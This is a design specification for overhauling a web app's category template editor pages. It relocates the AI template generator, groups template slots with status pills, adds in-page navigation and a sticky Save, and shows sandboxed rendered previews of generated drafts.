# Category template editor UX overhaul

Date: 2026-12-11. Branch: `feat/category-editor-ux`.

Applies to the three template carrier editors, which share one structure:
`templates/createCategory.tpl`, `templates/createResourceCategory.tpl`,
`templates/createNoteType.tpl` (create and edit).

## Problem

Today the page is one long column:

1. Name, Description.
2. **Reuse & Presets** (closed `<details>`): Start from preset, Copy from existing,
   **Generate whole template from a description** (prompt, 13 section checkboxes, run
   progress, draft review), Export bundle, Import bundle, the revision-load notice.
3. **Custom Templates** fieldset: intro, Reference toggle, docs links, "Preview against",
   then 12 to 15 closed slot clusters in a flat list, then Custom CSS and (note types) "Apply
   templates to public share pages".
4. Meta JSON Schema, Indexed metadata keys, (resource categories) Auto-Detect Rules.
5. Section Visibility.
6. Cancel / Save.

What is wrong:

- **P1. Generation is filed under reuse.** It writes new templates, yet it sits in a closed
  panel named "Reuse & Presets", far from the slots it writes and from the "Preview against"
  entity it sends as the sample.
- **P2. The slot list is flat and opaque.** Twelve identical closed rows; the order ignores
  the grouping the Reference panel uses; a closed row does not say where the slot renders or
  whether it holds anything.
- **P3. A 3,300px form with no way to move around it,** and Save only at the very bottom.
  The 400px sidebar column is empty apart from two timestamps.
- **P4. Repetition.** Every cluster repeats "Generate updates this template and its CSS
  together. Review both before saving."
- **P5 (side quest). The whole-template draft review shows only code.** Each field is a
  before/after line, a diff and a `<pre>`. The reader has to imagine the result.

## Scope

The request was to improve the UX, UI and design of the category editors, prompted by the
whole-template generator sitting under "Reuse & Presets", plus rendered previews for
whole-template drafts. So this covers the editor page as a whole (P1 to P5), not only the
misfiled panel. The delivery order puts the generator move and the draft previews first, so
the original complaint is fixed by the earliest commits, and every later step stands on its
own.

## Goals

1. Generation lives in the Templates section, under its own heading, next to "Preview
   against". The reuse panel holds no generation controls.
2. The reuse panel is named for what it does.
3. The slots are grouped, and each closed row says where it renders and whether it is
   customised.
4. The page can be navigated, and Save is reachable from anywhere on it (desktop).
5. A whole-template draft is reviewed by its rendered result, with the code one click away.

Non-goals: changing generation, Apply, presets, the bundle format or the API (beyond one
preview flag); the per-slot generator's own review (it already sits above its slot's
preview). Choosing which sections of a draft to apply is a separate follow-up.

## Design

### Page order

One order on create and edit, each a `<section id=…>` with an `<h2>` and `aria-labelledby`:

```
[error banner / revision preload status]                       (unchanged)
Page actions: [View template history] (edit only, as today)
<section id="editor-details">    Details: Name, Description, (RC) Auto-Detect Rules
<section id="editor-start">      Reuse a template: the reuse panel
<section id="editor-templates">  Templates
<section id="editor-metadata">   Metadata: Meta JSON Schema + Visual Editor, Indexed keys
<section id="editor-layout">     Section visibility
end row: Cancel · Save                                          (as today)
```

Templates come before Metadata: they are why most people open an existing category, and the
user asked for generation to be found with the templates. A new category with no schema is
handled where it matters, by one notice in the generator (below). Auto-Detect Rules decide
which resources belong to a resource category, so they join Details.

Import and Export of a bundle file stay together in the reuse panel: they are one round
trip, and the panel's name says "bundle file".

### Wireframe, desktop 1400px

```
+---------------------------------------------------------------+--------------------+
| Edit Category                                      (h1)       | On this page       |
| [View template history]                                       |  Details           |
|                                                               |  Reuse a template  |
| ## Details                                                    |  Templates         |
|   Name           [____________]                               |   Generate with AI |
|   Description    [markdown editor ...........................]|   Detail page      |
|                                                               |   Cards & previews |
| ## Reuse a template                                           |   List pages       |
|   > Preset, copy or bundle file                  (closed)     |   Query & pickers  |
|                                                               |   Shared styling   |
| ## Templates                                                  |  Metadata          |
|   intro · Escape-then-Tab line · > Reference · docs links     |  Section visibility|
|   Preview against [Pancakes x]  [Refresh all previews]        |                    |
|   | ### Generate templates with AI          (amber left rule) |  Updated ...       |
|   | [describe the templates ...    ] [Generate templates]     |                    |
|   | > Choose sections: Generator chooses                      |  [      Save     ]|
|   [Expand all] [Collapse all]                                 |  (draft line)      |
|   ### Detail page                                             |                    |
|   > Header       Top of the detail page            [Custom]   |                    |
|   > Sidebar      The detail page sidebar           [Not set]  |                    |
|   ### Cards and previews ...                                  |                    |
|   ### Shared styling                                          |                    |
|   > Shared CSS   Styles every slot above           [Not set]  |                    |
| ## Metadata ...                                               |                    |
| ## Section visibility ...                                     |                    |
|===============================================================|                    |
|                                              [Cancel] [Save]  |                    |
+---------------------------------------------------------------+--------------------+
```

At 390px: the layout's sidebar disclosure ("On this page") is first and closed, as every
page's sidebar is there; sections stack; a cluster summary wraps its hint under the name and
keeps the status on the first line; the form ends with Cancel and Save as today.

### Visual spec

The Templates fieldset's box (border, `bg-stone-50/50`) goes; sections are separated by
their headings and space, so the page is no longer boxes inside boxes.

| Element | Treatment |
|---|---|
| Section `h2` | `text-lg font-semibold font-mono text-stone-900`, `border-b border-stone-300 pb-1`, `mt-10` (2.5rem) above, `mb-4` below. Every section looks the same; content differs, chrome does not. |
| Group `h3` | `text-xs font-mono font-semibold uppercase tracking-wider text-stone-700`, `mt-6 mb-2`. Case, tracking and size set it apart from the `text-sm font-medium` names in the rows under it, so it reads as a label over them, not as one more row. |
| Cluster row (summary) | The existing `.template-cluster` row: `border border-stone-200 rounded bg-white`, `min-h-11` (44px), `px-3 py-2`, rows `space-y-1`. Name `text-sm font-medium text-stone-800`; hint `text-xs text-stone-600` (7:1 on white); pill right-aligned. |
| Status pill | `text-xs font-mono px-2 py-0.5 rounded-full border`; Custom filled, `bg-stone-800 border-stone-800 text-white font-semibold` (in forced colours the border remains); CSS only `border-dashed border-stone-700 text-stone-800 bg-white`; Uses Summary and Not set quiet, `border-transparent text-stone-500` (4.8:1 on white), so filled rows stand out in a mostly empty list. |
| Generator block | No border box (a tint and a rule): `border-l-4 border-amber-600 bg-amber-50/40 pl-4 pr-3 py-3`, h3 "Generate templates with AI" in `text-base font-semibold text-stone-900`, the largest text in the Templates section after its h2, because it is the action area the change was made for, not a list. The tint is amber-50 at 40% over white (about `#fffdf6`): `text-stone-900` on it is above 15:1, the `text-stone-600` lines above 7:1 and the amber-800 notice link above 6:1. `mt-6` above and below it, then Expand all / Collapse all and the first group. |
| Review item | `<details>` row `border-b border-stone-200 py-2`; summary `text-sm font-medium`, its diff stat `text-xs font-mono text-stone-600`; open body `pl-4 space-y-2`. |
| Preview frame | `border border-stone-300 rounded bg-white`, a 1.75rem header bar `bg-amber-50 text-xs font-mono` reading "Draft preview" (or "Draft preview (static, incomplete)"). |
| Nav | `text-sm`, links `py-1` (24px targets), nested group links `pl-3 text-stone-700`; current link `font-semibold text-stone-900` with `border-l-2 border-stone-800`. Save below it: full-width filled amber, `mt-4`. |
| Buttons | Filled amber: Save, Apply. Amber outline `text-sm px-4 py-2`: Generate templates. Stone outline `text-xs px-2 py-1` (24px tall): per-slot Generate, Format, History, Expand all, Collapse all. |

### Reuse panel

The section is an `<h2>` "Reuse a template" followed directly by a `<details>` whose summary
reads "Preset, copy or bundle file" (a heading inside a `<summary>` is flattened by several
browser and screen-reader pairs, so the two stay separate). The nav link to `#editor-start`
focuses the h2; the summary is the next Tab stop. It holds preset, copy, and the bundle file's Import and Export; preset,
copy and import are still behind the existing overwrite confirmation. It is open on create pages, where starting from something matters most, and
closed on edit pages. It has no "generation moved" notice: the generator is one heading below
it, always visible, and a permanent migration note would be clutter. The revision-load notice keeps working as today
(it opens the panel and takes focus).

### Generator

A block in the Templates section after "Preview against", with a 4px amber left rule and
`pl-4` (no box), an `<h3>` "Generate templates with AI", and one row: the prompt (a two-row
textarea that grows, with a visible `<label>` above it, "Describe the templates you want"; a
placeholder is not a label), the button "Generate templates", and a "Choose sections" disclosure
whose summary says "Generator chooses" or "N selected". Inside the disclosure the section
checkboxes (13 on a category) are grouped under the same five group names (from step 4;
a flat list until then). Under the row, one visible line, kept from today's longer
paragraph and also the prompt's `aria-describedby`: "Shows exactly what would go to the AI
provider (this description, the Meta schema, a sample entity) and sends it only when you
approve. Nothing is filled until you press Apply." The line "Writes several sections at once.
Each slot also has its own Generate." sits inside the disclosure.

It is always visible. Generating only produces a draft; nothing changes before Apply and its
overwrite confirmation, so an exposed prompt cannot destroy authored work.

One notice under the row, only when it applies: with an empty Meta schema (blank, or JSON
that parses to an object with no `properties` or an empty `properties` object; JSON that
does not parse counts as not empty, since its own lint already reports it; the notice is
static text, not a live region, because it describes a state the author can see rather than
an event), "The Meta schema has no fields yet, so generated templates can rely only on
built-in fields and on whatever the sample entities hold. Add fields under Metadata", linked
to `#editor-metadata`. When no "Preview against" entity is chosen, the existing
`templatePreviewContext` message above already says so; the generator does not repeat it.

The run, review, error and applied states keep today's behaviour from `templateBundle.js` and
`generationEndNotice.js` (focus parks on the status line while running; the end-of-run notice
leads to the review; focus returns to Generate after Apply, Discard or an error). The specs
that pin them pass unchanged apart from selectors.

**Component split.** `templateBundle` holds reuse and generation state in one Alpine
component mounted on the reuse panel. Moving the generator out of that subtree needs a
second mount: `templateBundle({ carrier, role: 'generate' })` in the Templates section,
whose `init()` computes the sections and does nothing else (no sources, presets, revision
listeners or URL revision load). The default role `'reuse'` keeps today's behaviour. Apply
already reports through the `announceApplied('generated')` document event, which the reuse
instance records, so revision provenance survives the split. Rejected: one x-data around both
places (it would wrap the clusters, whose `templateGeneration` components share property
names, and Alpine writes undeclared properties to the outermost scope); `x-teleport` (with
`x-ref`/`x-if` it has broken this codebase twice).

Why a role flag and not a separate `templateGenerate` component: generation and reuse share
the form plumbing (`getEditor`, `setEditor`, `setSectionConfig`, `confirmOverwrite`,
`notify`, `editorsReady`) and 1,053 lines of tests pin them through one factory. Extracting
the generation half into its own component is a refactor with no user-visible effect; the
flag moves the UI now with the tested code unchanged, and an extraction can follow. The flag
only selects what `init()` starts; every method exists in both, and the table below is what
each one uses.

**The store.** One Alpine store, `templateEditor` (`locked`, `running`, `pending`),
registered in step 1, which also starts writing `running` and `pending`, so the step 3 nav's
draft line works the moment it lands by a new `src/components/templateEditorStore.js` imported from
`main.js`, with `locked` read from the form's `data-revision-locked` at registration. Step 1
writes `running` and `pending`; step 3 adds the nav Save that reads `locked`; step 5 adds the
guard that reads `running` and `pending`.

What each instance owns, so nothing is shared by accident:

| State or behaviour | `reuse` (reuse panel) | `generate` (generator block) |
|---|---|---|
| sources, presets, copy, import, URL revision load, revision notice | yes | no |
| `REVISION_APPLIED_EVENT` and `REVISION_WRITE_EVENT` listeners, `appliedEntries` (posted with Save) | yes | no |
| prompt, sections, run, `pendingDraft`, `groundingChanged`, Review again, Apply, Discard | no | yes |
| `message` status line, `_busyRegion`, `_panel` (its own `$root`) | its own | its own |
| `data-generation-host` (where the end-of-run notice looks for the review) | its own | its own |

`editorsReady` is a module function with no instance state. Everything the generator sends
is read from the form at send time, as today: `getEditor` queries `[name=…]` on the whole
document, so it reads the slot editors, the Meta schema and the Section visibility input
wherever they sit; the entity comes from the shared `templatePreview` store. Nothing it
reads lives in the reuse instance. `groundingChanged` and Review again are set from the
server's 409 reply to this instance's own request. The empty-schema notice reads
`[name="MetaSchema"]` the same way, at init and whenever focus enters the generator block
(`@focusin`), the moment the author is about to use it, so an edit in Metadata is reflected
without any new change event. It is also re-checked when Generate is pressed and each time the block scrolls into view
(an IntersectionObserver), which covers a schema written by the Visual Editor or a preset
without focus ever entering the block. The only link between the two is
the document event `announceApplied('generated')`, dispatched by Apply and recorded by the
reuse instance. Both are rendered by every carrier editor, so neither runs alone; if the
reuse panel were ever removed, generation still works and only the revision provenance entry
is lost. A vitest pins the `generate` role's empty init and that Apply dispatches the event.

### Slot groups and clusters

A new partial `templates/partials/form/templateSlotCluster.tpl` replaces the hand-copied
cluster blocks (parameters `slot`, `label`, `hint`, `description`, `value`, `cssValue`).
Each editor still binds `value=<carrier>.<Slot> ` and `cssValue=<carrier>.<Slot>CSS `, so
`internal/arch/template_slot_wiring_test.go` finds every binding; status is computed in the
browser from the editors, so no server-side read of a slot field is added (it would count as
a render site in `TestEveryCustomSlotIsRendered`).

Groups, as `<h3>`, the same groups as today's Reference "Slot Locations" (whose "Query
results and styling" becomes "Query results and pickers" and "Shared styling"):

| Group | Category | Resource category | Note type |
|---|---|---|---|
| Detail page | Header, Sidebar, Own Entities, Detail Footer | Header, Sidebar, Preview, Detail Footer | Header, Sidebar, Detail Footer |
| Cards and previews | Summary, Avatar, Hover Card, Panel Summary | Summary, Avatar, Hover Card, Panel Summary, Lightbox, Table Cell | Summary, Avatar, Hover Card, Panel Summary |
| List pages | List Header, List Footer | same | same |
| Query results and pickers | MRQL Result, Entity Picker Result | same | same |
| Shared styling | Shared CSS | Shared CSS | Shared CSS (with the share-page opt-in inside) |

**The Shared CSS cluster** uses the same partial with `cssOnly: true`: its summary reads
"Shared CSS", hint "Styles every slot above", status Custom or Not set. Inside: the toolbar
(help, Format, History), the existing CSS generator ("Generate Shared CSS"), and the
`CustomCSS` editor directly, 12 lines, with no template editor, preview or nested
disclosure. On note types the "Apply templates to public share pages" checkbox follows the
editor inside the same cluster, with its existing help text.

**Cluster summary:** name without the "Custom " prefix ("Header"; the group gives the
context), a one-line hint, and a status pill:

- **Custom**: the template has content. Filled dark pill, white text.
- **CSS only**: only its CSS has content. Dashed dark border, `text-stone-800`.
- **Uses Summary** (Hover Card and Panel Summary only): both empty, so the slot renders the
  Summary slot's output (custom or built-in). Quiet, like Not set. Static per slot,
  so it needs no read of the Summary field.
- **Not set**: both empty, every other slot. Quiet: no visible border, `text-stone-500`. ("Not set", not "Built-in" or
  "Default": several slots, such as List Header and Shared CSS, have no built-in rendering,
  and Section visibility already uses "Default".)

The words carry the meaning; fill and border style (filled, dashed, none) keep them apart,
and in forced colours, where fills drop, Custom keeps a solid border, CSS only a dashed one
and the quiet states none. Pills are stone, not amber, because amber marks
actions and the pending draft on this page. The partial renders the first status on the server
from its `value` and `cssValue` parameters (no flash before the editors mount, and no new
read of a slot field: the arch test counts `.Field` reads, and the partial reads its
parameters); after that, Alpine updates it when an editor changes, including by a preset,
copy, import, revision load or Apply. "Has content" means non-empty after trimming
whitespace.

Markup, with no `aria-label`, so the accessible name is computed from the visible text and
contains it (2.5.3):

```
<summary aria-describedby="hint-CustomHeader">
  <span class="name">Header</span><span class="sr-only">,</span>
  <span class="pill" x-text="statusLabel">Custom</span>
  <span id="hint-CustomHeader" aria-hidden="true">Top of the detail page</span>
</summary>
```

The name is "Header, Custom" (the `aria-hidden` hint is left out of the name) and the
description is the hint (`aria-describedby` still reads an `aria-hidden` element).

**One source per fact.** Today each editor's Reference panel has a "Slot Locations" list
(one `<dt>`/`<dd>` per slot, grouped under the same headings), and each cluster has its own
`description`. The Slot Locations list leaves the Reference panel (no test reads it): each
`<dd>` becomes its cluster's `description`, shown on the cluster's toolbar line, and the
List pages note ("Rendered against the category itself…") becomes that group's intro
paragraph. The short hint is a parameter of the same `templateSlotCluster` include, so each
slot's location text exists once per editor, in that include call. The Reference panel keeps
Shortcodes and the rest. The group of each section in the generator's "Choose sections"
list is read from the clusters' `data-template-group` attributes, not from a second JS map.

Hints:

| Slot | Hint |
|---|---|
| Header | Top of the detail page |
| Sidebar | The detail page sidebar |
| Own Entities | Replaces the owned notes, groups and resources lists |
| Preview | Replaces the file preview on the detail page |
| Detail Footer | Bottom of the detail page |
| Summary | On cards in lists, under the title |
| Avatar | Replaces the initials avatar on cards |
| Hover Card | Shown when hovering a link; falls back to Summary |
| Panel Summary | Cards in other pages' panels; falls back to Summary |
| Lightbox | Beside the file in the lightbox |
| Table Cell | The cell in table views |
| List Header | Above results filtered to this category |
| List Footer | Below those results |
| MRQL Result | Each result of an [mrql] query |
| Entity Picker Result | Each result in entity pickers |
| Shared CSS | Styles every slot above |

"Expand all" and "Collapse all" sit above the first group. Opening is cheap: the code
editors already mount at page load inside closed clusters, and a slot preview requests a
render only when its frame is in view (`slotPreview`'s IntersectionObserver), so Expand all
on 15 clusters renders the two or three previews on screen, not 15. A test pins it. They say what they did ("Opened
all N slots", with N the count of clusters in the page, "Closed all slots") in one visually hidden `<p role="status">` next to them,
owned by a small `templateSlotGroups` Alpine component on the group container, which also
owns the two buttons; nothing else writes to it. It clears the text and sets it again in
the next tick, so pressing the same button twice announces twice. Clusters are closed on load: the pills say what
each holds, and opening eight Custom clusters on every visit would rebuild the 3,300px wall.
When clusters open, as one rule:

| Trigger | Clusters it opens | Status |
|---|---|---|
| Page load | none | none |
| Typing in an editor | its own (already open to be typed in; the `@input` listener stays as a guard for a focus that arrives through a link) | none |
| Expand all / Collapse all | all / none | "Opened all N slots" / "Closed all slots" |
| Preset, copy, import, URL revision load (reuse panel) | the first three it wrote, in page order | reuse panel's line names every slot it wrote |
| Whole-template Apply (generator) | the first three it wrote, in page order | generator's line names every slot it wrote |
| Per-slot generator Apply, History dialog apply | none (they act inside an open cluster) | their own, unchanged |

Today `@template-slot-changed="$el.open = true"` on every cluster opens all written ones, so
a 13-slot fill rebuilt the wall; that listener is removed and the fill code opens the first
three itself. The status line ("Filled Header, Summary, Hover Card, List Header and MRQL
Result. Press Save to keep them.") is the instance's `message`, so it stays until that
control's next action; the pills of the closed ones have changed, and the line names them.
Several may be open at once (authors compare Summary
with Hover Card).

**Inside a cluster**, top to bottom, full width (no label column):

1. Toolbar: the slot's one-sentence help at left; Format and History at right.
2. The per-slot generator (unchanged behaviour; its own hint says once what P4 repeated).
3. Template editor, label above, 12 lines.
4. Preview, directly under the template.
5. "CSS for this slot", a nested disclosure, closed when that CSS is empty and open when it
   has content; editor 8 lines.

Target: an open cluster with empty CSS is at most about 700px tall at 1400px (about 1,000px
today), so code and render share one screen. Side by side was rejected: two 540px columns
are too narrow for template lines.

**The other sections.** `metadataIndexes.tpl` and `sectionConfigForm.tpl` are included only
by these three editors. Their outer bordered `<fieldset>` and `legend` stay (the fieldset
groups the controls for assistive technology); `sectionConfigForm.tpl`'s legend becomes
`sr-only`, because the section's h2 "Section visibility" says the same, and its outer border
goes; the metadata indexes legend stays visible as the sub-heading under h2 Metadata. With
`stacked`, the Meta schema's label row is "Meta JSON Schema" at left with the Visual Editor
and Generate Meta schema buttons at its right end, the editor full width under it.
Auto-Detect Rules moves into Details with `stacked`.

`createFormCodeEditorInput.tpl`, `createFormTextInput.tpl`, `createFormMarkdownInput.tpl`
and `createFormTextareaInput.tpl` gain a `stacked` parameter (label above, full width); these
three editors use it for every field, so the page has one label style. Other callers are
unchanged. Name stays `max-w-lg`.

### Heading outline

```
h1 Edit Category                                   (layout)
  h2 Details
  h2 Reuse a template
  h2 Templates
    h3 Generate templates with AI
      h4 Draft ready / Draft needs review          (the review region, while a draft exists)
    h3 Detail page · h3 Cards and previews · h3 List pages
    h3 Query results and pickers · h3 Shared styling
  h2 Metadata
  h2 Section visibility
```

The Reference panel's remaining headings (today `h2` "Shortcodes" and the like inside the
Templates section) become `h3` within its disclosure, placed before the generator. Cluster
summaries are not headings.

### Keyboard and names

- One visible line in the Templates intro: "In a code editor, Tab indents. Press Escape,
  then Tab, to leave it." Every code editor on the page adds its id to `aria-describedby`.
  The markdown Description editor does not trap Tab (`markdownEditor.js` has no
  `indentWithTab`), which is why the line says "code editor".
- Every per-slot button names its slot, including the ones inside "CSS for this slot":
  "Format Header CSS", "Header CSS history", and the preview's existing "Refresh the preview
  of Header". The cluster's single Generate writes the template and its CSS, so it is
  "Generate Header". In general: "Generate Header" (visible "Generate", the slot in a
  visually hidden span, so the visible text is part of the name, WCAG 2.5.3), "Format
  Header", "Header history". The CSS and schema generators become "Generate Shared CSS" and
  "Generate Meta schema". A test asserts no two buttons in `#editor-templates` share a name.
- Button tiers: filled amber for commit actions (Save, Apply); amber outline, `text-sm` and
  `px-4 py-2`, for "Generate templates"; stone outline, `text-xs` and `px-2 py-1` (rank by
  size as well as colour), for the per-slot, CSS and schema Generate buttons (up to 17 of
  them), Format and History.

### On this page

`templates/partials/form/templateEditorNav.tpl`, included in each editor's
`{% block sidebar %}`, with `{% block sidebarLabel %}On this page{% endblock %}`:
`<nav aria-label="On this page">` with the five sections and, nested under Templates,
"Generate with AI" and the five groups (labels as the group headings, with "and" written
"&" where the 16rem column needs it: "Query results & pickers"). Eleven plain links, no counts or statuses (the
rows carry those).

- Links are ordinary anchors, so they work without JS. A small Alpine component moves focus
  to the target heading (`tabindex="-1"`) on activation, and marks one link
  `aria-current="location"`: the deepest section or group in view (IntersectionObserver).
  The nav's `x-data` element wraps the links, the Save button and the draft line (an Alpine
  directive is inert without an `x-data` ancestor, and the sidebar is outside the form's).
  The current link is `font-semibold text-stone-900` with a 2px `stone-800` left rule
  (amber is kept for actions and the pending draft).
- Desktop (above 900px, the breakpoint of the layout's `matchMedia('(max-width: 900px)')`
  script): the layout's sidebar disclosure is open, as on every page. The disclosure itself
  becomes sticky, the rule list filters already use (`position: sticky; top: 3rem;
  align-self: start` on `.content .filter-disclosure`), scoped to `.content--editor-nav`; no
  ancestor sets `overflow`. The disclosure itself gets `max-height: calc(100vh - 4rem);
  overflow-y: auto`, which bounds the whole sticky box, so the timestamps and any plugin
  `sidebar_top`/`sidebar_bottom` content scroll inside it rather than pushing the links out
  of reach. The layout renders `plugin_slot "sidebar_top"` and the timestamps before
  `{% block sidebar %}`, so any plugin content there sits above the nav (none by default);
  the nav and Save come first within the block.
  `.content.content--editor-nav { grid-template-columns: minmax(0, 1fr) 16rem; }` replaces
  the 400px column on these pages only. The column is 16rem on these pages
  (`{% block contentModifier %} content--editor-nav{% endblock %}`), not 400px.
- At 900px and below: the layout already closes that disclosure before first paint and puts
  it at the top, where it holds the nav and the Save described below.
- DOM order: the layout puts the sidebar before `<main>`, so the nav is reached by Tab
  before the form. The layout's "Skip to main content" targets `#main-content`, which is the
  whole grid, so it lands before the nav; the page's `{% block skiplinks %}` therefore adds
  "Skip to the editor" (to the
  Details heading) next to "Skip to main content".
- The document already has `scroll-padding-top: 3rem` for the sticky header, so jumps land
  clear of it with no per-heading margin; links are `py-1` (24px targets); no smooth scrolling under
  `prefers-reduced-motion: reduce`.

### Save beside the nav, and the pending-draft guard

No bar is pinned to the viewport bottom (`base.tpl` removed one for covering content at every
scroll offset, finding 102). The sticky sidebar box already exists on desktop, so Save goes
there:

- **Desktop (above 900px).** Under the nav links, in the same sticky box: a "Save" button
  (`type="submit" form="template-editor-form"`; each editor's `<form>`, which has no id
  today, gets `id="template-editor-form"`; filled amber, full width of the 16rem column) and, while
  a generated draft is pending, a line "Generated draft not applied" linking to the review
  heading. The end-of-form row (Cancel, Save) stays where it is, so the form still ends with
  its actions. The box's `max-height` and `overflow-y: auto` keep Save reachable on short
  viewports, because the nav is 11 one-line links and Save sits right after them.
- **The nav Save follows the form's locks.** The sidebar is outside the `<form>`, so the
  form's `inert` does not reach it. `templateBundle` already sets and clears the form's
  lock in one place (the revision loader's lock and unlock, `form.inert = …`); the same two
  lines set `Alpine.store('templateEditor').locked`, and the nav Save has
  `:disabled="$store.templateEditor.locked"`. The store is registered at load with `locked`
  read from the server-rendered `data-revision-locked`, so the first paint is right. Both
  Save buttons are named "Save": they are the same action, so one name is right (the
  duplicate-name test covers `#editor-templates`, which holds neither). Existing specs that
  find `getByRole('button', { name: 'Save' })` on these pages would hit two matches; step 3
  scopes them to the form (`#template-editor-form`) in the same commit.
- **900px and below.** The sidebar is the closed "On this page" disclosure at the top, and
  holds the same Save and draft line when opened. The form's own end row is the main Save, as
  today. Nothing is pinned, so nothing covers the soft keyboard or content, and no extra
  links are added: the sections stack in the order the nav lists, and the disclosure works
  as on every other page. P3 is therefore only partly solved on narrow screens: the grouped,
  closed clusters make the page far shorter there, but there is no in-page navigation beyond
  the disclosure at the top; a narrow-screen affordance is a follow-up. At this width a
  pending draft
  is signalled by the generator's own status line and review region, which are where the
  draft is, and by the leave prompt; the nav's draft line is inside the closed
  disclosure. The generator row stacks at 390px: the prompt full width, then "Generate
  templates" and "Choose sections" on one line; the amber rule is 4px of the indent.
- **Channel.** The `generate` instance mirrors `!!pendingDraft` and its `generating` flag
  into the same store (`$store.templateEditor.pending`, `.running`) in a `$watch`; the nav's
  draft line and the `beforeunload` handler read only the store. The draft line is in a
  `role="status"` element that is empty on load, so it is announced once when a draft
  arrives.
- **Leaving with a draft or a run in flight asks first** (`beforeunload`, as
  `resourceUpload.js` does), and that includes pressing Save: submitting navigates, so the
  browser's own "Leave site?" prompt appears, which is correct, because saving drops the
  unapplied draft. No custom Save dialog: the native prompt already covers it. Apply and
  Discard clear the pending state. The draft is the only work on this page that exists
  nowhere else (a model run produced it, and none of it is in the form), and its state is
  one property, so the guard cannot misfire.
- **No general unsaved-changes tracking.** A correct baseline needs every hydrating control
  (markdown Description, code editors, `metadataIndexes`, the schema editor, Section
  visibility) settled, and new change events in two of them; a false "Unsaved changes" on a
  fresh page would teach people to ignore it. It is a follow-up.
- **Failed save.** The server re-renders the form with the error banner at the top
  (`role="alert"`, existing); the banner gets `tabindex="-1"` and takes focus on load.

### Draft review with previews (side quest)

`templateBundleTools.tpl` loses the generation half; a new
`templates/partials/form/templateBundleGenerate.tpl` holds it. The review keeps today's
region, header, Apply and Discard, explanation, issue lists and summary line, and today's
Apply (all applicable fields, the existing overwrite confirmation). What changes is each
section's entry:

```
<section data-generation-review aria-labelledby=…>             (existing region and focus target)
  header: "Draft ready" / "Draft needs review" · previewed against Pancakes
          [Apply] [Discard]                                     (existing)
  explanation, failed slots, whole-reply issues, "3 slots change, 1 unchanged"   (existing)
  <ul> one item per returned section (a template with its CSS; Shared CSS alone)
     <details> summary: Header · +12 −3 lines · runs code once applied
        1. issues for this section, if any                      (existing wording)
        2. [ Draft preview of Header ]                          (rendered, sandboxed)
        3. one note line under it
        4. <details> Show code: before/after text, line diff, full draft text (closed)
     unchanged: "Sidebar · unchanged" (a line, no disclosure); blocked or failed: the reason
  [Apply]                                                       (again after the last item)
</section>
```

- **Counts.** Slots per carrier, Shared CSS included: category 13, resource category 15,
  note type 12. Code never hard-codes them: it counts the rendered clusters.
- **The list is the compact summary.** Each changed section is a native `<details>` whose
  summary is one line (name, diff stat, "runs code once applied" when it does). Nothing
  interactive sits in the summary. Unchanged, blocked and failed sections are one plain line
  each (no disclosure), and whole-reply issues and failed slots stay in the existing lists
  above the items. Which items are open on arrival:

  | Draft | Open items |
  |---|---|
  | No section-level issue, at least 640px wide | the first three changed sections |
  | No section-level issue, under 640px | the first changed section |
  | One or more changed sections carry an issue | the first changed section with an issue, only |
  | No changed section (everything unchanged, blocked or failed) | none |

  "Show code" is closed on arrival in every case, as asked. so the preview is the first thing seen; the rest are
  one line each, and a 13-section draft is about 13 lines plus three previews. Frames render
  only when opened and in view (the IntersectionObserver `slotPreview` already has).
- **One note line** under each preview: "Static preview: scripts, links and plugin
  shortcodes run after Apply." or, when the draft has Alpine attributes, "Static preview: it
  does not run Alpine (N attributes), scripts, links or plugin shortcodes. Apply, then check
  the slot's live preview; nothing is saved until Save." One line, not two.
- **The totals line** above the list ("3 slots change, 1 unchanged") stays: it is the only
  place the unchanged and not-applied sections are counted; each summary carries only its own
  line counts.
- **Show code** is a closed `<details>` per section holding today's line diff and full draft
  text, template then CSS. That is the user's "collapsed code changes".
- **Preview.** Each item mounts the existing `slotPreview` component with its `fields`
  option, the fixed-values path the History compare already uses, set to
  `{ ...snapshot, ...draftFields }`, plus two new options: `static: true` (below) and
  `entityId`, which pins the entity instead of following the shared picker. So it renders
  the generation `snapshot` with the draft's fields over it, rendered against
  the entity that was chosen when Generate was pressed (the request already sends
  `entityId`; the draft keeps it), and the header names it, so changing "Preview against"
  during review does not change what the draft is shown against. It uses `cssCascade`, so a
  Shared CSS change shows in every preview.
- **Size and keyboard.** Frames are 10rem tall for small renders (Summary, Avatar, Hover
  Card, Panel Summary, Table Cell, MRQL Result, Entity Picker Result) and 16rem for the rest;
  a longer render scrolls inside its frame. Each frame is one Tab stop with the app's focus
  ring on its wrapper (`:focus-within`). In Chromium and Firefox, Tab moves focus into the
  frame's document and the arrow keys scroll it; Safari skips iframes in the Tab order
  unless "Press Tab to highlight each item" is on. In every browser "Show code" holds the
  full draft as text, which is the keyboard fallback for a render longer than its frame
  (Verification 7: the E2E suite runs Chromium only, so Chromium is asserted there and
  Firefox and Safari are checked by hand). A
  screen reader reads it under its title "Draft preview of Header". "Show code" holds the
  same content as text. (A sandboxed frame without scripts cannot be measured, so there is no
  auto-height.) Per open section the keyboard meets its summary, the frame and "Show code". On desktop the nav box's "Generated draft not applied" links to the
  review heading, so Apply is one step away from anywhere on the page.
- **Alpine in drafts.** The generator is told Alpine works in most slots, so drafts use it.
  The static frame cannot run it, so Alpine markup renders as plain HTML: `x-text` content is
  empty, `x-show` and `x-if` content is shown, `x-for` renders its template once or not at
  all. When a section's draft has any `x-`, `@` or `:` attribute, the note line says so (see
  One note line). When it uses `x-text`, `x-html`, `x-for` or `x-if`, the ones that change
  what is shown, the frame's header reads "Draft preview (static, incomplete)", so a blank
  or over-full picture is labelled as such; the code stays one click away under "Show code".
  How often drafts hit this is measured on real generations during step 2 (Verification 2)
  and reported in the Review section; the generator prompt is not changed here. A partial evaluator for the common
  directives was drafted and cut: a second, partial Alpine looks right in some places and
  wrong in others, which is worse than a frame that is plainly static and says so. A "Run
  preview" that executes the draft was considered and rejected: a running script can navigate its own frame to any URL (the one
  thing neither a sandbox nor a CSP blocks), which breaks the rule that nothing generated
  reaches another origin before Apply. Apply is the opt-in, and it is undoable until Save
  (Cancel, or undo in each editor).
- **States** reuse `slotPreview`'s: "Rendering…", an error with Refresh, and "Nothing to
  preview against yet" with no entity. A Shared-CSS-only draft shows code only, with "Shared
  CSS styles every slot; their previews show it after Apply." List header and footer on a
  create form keep today's "Save this category first…" message.
- **After Apply** the region is removed (as today) and focus returns to "Generate
  templates". Until step 4 the written clusters open, as today. From step 4 the first three
  written clusters open (the review's rule), the rest stay closed with their pills updated,
  and the generator's own existing status line
  (`bundleStatus`, the `generate` instance's `message`) names them: "Filled Header, Summary
  and Hover Card. Press Save to keep them."

